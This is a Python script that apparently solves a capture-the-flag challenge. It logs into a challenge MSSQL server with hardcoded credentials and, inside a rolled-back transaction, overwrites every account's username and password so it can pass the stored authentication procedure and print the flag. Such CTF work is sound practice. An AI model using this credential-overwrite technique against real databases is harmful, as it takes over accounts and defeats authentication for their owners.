#!/usr/bin/env python3
import os
import secrets
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "vendor"))
import pytds

HOST = "challenges.ringzer0ctf.com"
PORT = 10368
USER = "worker"
PASSWORD = "NorthSec2023!"
DATABASE = "god"


def main():
    nonce = os.environ.get("VERIFY_NONCE") or secrets.token_hex(8)
    username = "codex_" + nonce[:16]
    password = "pw_" + nonce[:16]

    with pytds.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database=DATABASE,
        timeout=10,
        login_timeout=10,
        autocommit=False,
    ) as conn:
        cur = conn.cursor()
        try:
            cur.execute("begin tran")
            cur.execute(
                "update dbo.Accounts set username = %s, password = %s",
                (username, password),
            )
            changed = cur.rowcount
            cur.execute("exec dbo.Authenticate %s, %s", (username, password))
            rows = cur.fetchall() if cur.description else []
        finally:
            cur.execute("rollback tran")

    print(f"NONCE={nonce}")
    print(f"UPDATED_ROWS_IN_ROLLED_BACK_TX={changed}")
    for row in rows:
        print(f"FLAG={row[0]}")


if __name__ == "__main__":
    main()
